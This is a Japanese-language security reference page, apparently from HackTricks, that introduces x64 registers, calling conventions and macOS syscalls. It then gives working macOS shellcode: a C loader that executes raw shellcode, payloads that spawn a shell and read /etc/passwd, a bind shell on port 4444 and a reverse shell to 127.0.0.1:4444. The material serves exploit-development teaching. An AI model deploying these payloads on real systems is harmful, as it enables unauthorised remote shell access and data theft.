# <span class="translation-source-anchor" id="introduction-to-x64"></span>x64の概要

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**x64の概要**

x64はx86-64またはAMD64とも呼ばれ、x86命令セットアーキテクチャを64ビットに拡張したものです。デスクトップおよびサーバーコンピューティングで広く使われ続けており、Intel搭載Macで採用されているアーキテクチャです。一方、Appleシリコン搭載Macではarm64が使われています。以下にまとめたレジスタ、命令セット、動作モードは、Intelのアーキテクチャマニュアルで定義されています。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**レジスタ**

x64はx86アーキテクチャを拡張したもので、**16個の汎用レジスタ**を備えています。レジスタ名は`rax`、`rbx`、`rcx`、`rdx`、`rbp`、`rsp`、`rsi`、`rdi`、`r8`から`r15`までです。これらの各レジスタには、**64ビット**（8バイト）の値を格納できます。また、互換性や特定の用途に対応するため、32ビット、16ビット、8ビットのサブレジスタも備えています。

1. **`rax`** - 従来、関数の**戻り値**に使用されます。
2. **`rbx`** - メモリ操作の**ベースレジスタ**としてよく使用されます。
3. **`rcx`** - **ループカウンター**によく使用されます。
4. **`rdx`** - 拡張算術演算など、さまざまな用途に使用されます。
5. **`rbp`** - スタックフレームの**ベースポインター**です。
6. **`rsp`** - **スタックポインター**で、スタックの先頭を追跡します。
7. **`rsi`** と **`rdi`** - 文字列／メモリ操作における**ソース**および**デスティネーション**のインデックスに使用されます。
8. **`r8`** から **`r15`** まで - x64で導入された追加の汎用レジスタです。

### <span class="translation-source-anchor" id="calling-convention"></span>**呼び出し規約**

x64の呼び出し規約は、オペレーティングシステムによって異なります。たとえば、次のようになります。

- **Windows**：最初の**4つのパラメーター**は、**`rcx`**、**`rdx`**、**`r8`**、**`r9`** の各レジスタで渡されます。それ以降のパラメーターはスタックにプッシュされます。戻り値は **`rax`** に格納されます。
- **System V（UNIX系システムで一般的）**：最初の**6つの整数またはポインターのパラメーター**は、**`rdi`**、**`rsi`**、**`rdx`**、**`rcx`**、**`r8`**、および **`r9`** の各レジスタで渡されます。戻り値も **`rax`** に格納されます。

関数の入力が6つを超える場合、**残りはスタック経由で渡されます**。スタックポインターである**RSP**は**16バイト境界にアラインメント**されている必要があります。つまり、関数呼び出しを行う前に、RSPが指すアドレスが16で割り切れる必要があります。つまり通常、関数を呼び出す前に、シェルコード内でRSPが適切にアラインされていることを確認する必要があります。ただし実際には、この要件を満たしていなくても、システムコールが正常に動作することはよくあります。

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Swiftの呼び出し規約

Swiftには、**独自の呼び出し規約**があり、[**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)で確認できます

### <span class="translation-source-anchor" id="common-instructions"></span>**一般的な命令**

x64命令には豊富な種類があり、以前のx86命令との互換性を維持しながら、新しい命令も導入されています。

- **`mov`**：値をある**レジスタ**または**メモリ位置**から別の場所へ**移動**します。
  - 例：`mov rax, rbx` — `rbx`の値を`rax`に移動します。
- **`push`** と **`pop`**：値を**スタック**にプッシュ、またはスタックからポップします。
  - 例：`push rax` — `rax`の値をスタックにプッシュします。
  - 例：`pop rax` — スタックの先頭の値を`rax`にポップします。
- **`add`** と **`sub`**：**加算**および**減算**の演算です。
  - 例：`add rax, rcx` — `rax`と`rcx`の値を加算し、その結果を`rax`に格納します。
- **`mul`** と **`div`**：**乗算**および**除算**の演算です。注：これらの命令には、オペランドの使用に関する固有の動作があります。
- **`call`** と **`ret`**：関数を**呼び出す**、および**関数から戻る**ために使用します。
- **`int`**：ソフトウェア**割り込み**を発生させるために使用します。例：`int 0x80`は、32ビット版x86 Linuxでシステムコールに使用されていました。
- **`cmp`**：2つの値を**比較**し、その結果に基づいてCPUのフラグを設定します。
  - 例：`cmp rax, rdx` — `rax`と`rdx`を比較します。
- **`je`、`jne`、`jl`、`jge`、...**：直前の`cmp`またはテストの結果に基づいて制御フローを変更する**条件付きジャンプ**命令です。
  - 例：`cmp rax, rdx`命令の後に`je label`を実行すると、`rax`が`rdx`と等しい場合に`label`へジャンプします。
- **`syscall`**：一部のx64システム（最新のUnixなど）で**システムコール**に使用します。
- **`sysenter`**：一部のプラットフォームで使用される、最適化された**システムコール**命令です。

### <span class="translation-source-anchor" id="function-prologue"></span>**関数プロローグ**

1. **古いベースポインタをスタックにプッシュする**：`push rbp`（呼び出し元のベースポインタを保存する）
2. **現在のスタックポインタをベースポインタに移す**：`mov rbp, rsp`（現在の関数用に新しいベースポインタを設定する）
3. **ローカル変数用の領域をスタックに確保する**：`sub rsp, <size>`（`<size>`は必要なバイト数）

### <span class="translation-source-anchor" id="function-epilogue"></span>**関数エピローグ**

1. **現在のベースポインタをスタックポインタに移す**：`mov rsp, rbp`（ローカル変数の領域を解放する）
2. **古いベースポインタをスタックからポップする**：`pop rbp`（呼び出し元のベースポインタを復元する）
3. **戻る**：`ret`（呼び出し元に制御を戻す）

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>システムコール

システムコールにはさまざまなクラスがあります。[**こちらで確認できます**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h)**：**

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

次に、各システムコール番号は[**このURLで確認できます**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)**：**

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

したがって、**Unix/BSDクラス**の`open`システムコール（**5**）を呼び出すには、`0x2000000`を加える必要があります

つまり、openを呼び出すシステムコール番号は`0x2000005`です

### <span class="translation-source-anchor" id="shellcodes"></span>シェルコード

コンパイル方法:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

バイト列の抽出方法:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>シェルコードをテストする C コード</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>シェル

以下の最小限の例では、macOSのx86-64システムコール規約を使用して`execve`を呼び出します。

対応するARM64実装と元のシェルコードのソースについては、[ARM64の基本アセンブリページ](arm64-basic-assembly.md#shell)を参照してください。

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>cat で読み込む

目標は`execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`を実行することです。そのため、第2引数（x1）はパラメータの配列です（メモリ上では、アドレスを格納したスタックを意味します）。

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>shでコマンドを実行する

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>バインドシェル

[https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)からのバインドシェル（**ポート 4444**）<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>リバースシェル

[https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)からのリバースシェル。**127.0.0.1:4444**へのリバースシェル<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Intel - Intel 64 および IA-32 アーキテクチャ ソフトウェア開発者マニュアル](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm - macOS TCP 4444 バインドシェル（ヌルフリー）シェルコード](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm - macOS 127.0.0.1:4444 リバースシェルシェルコード](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
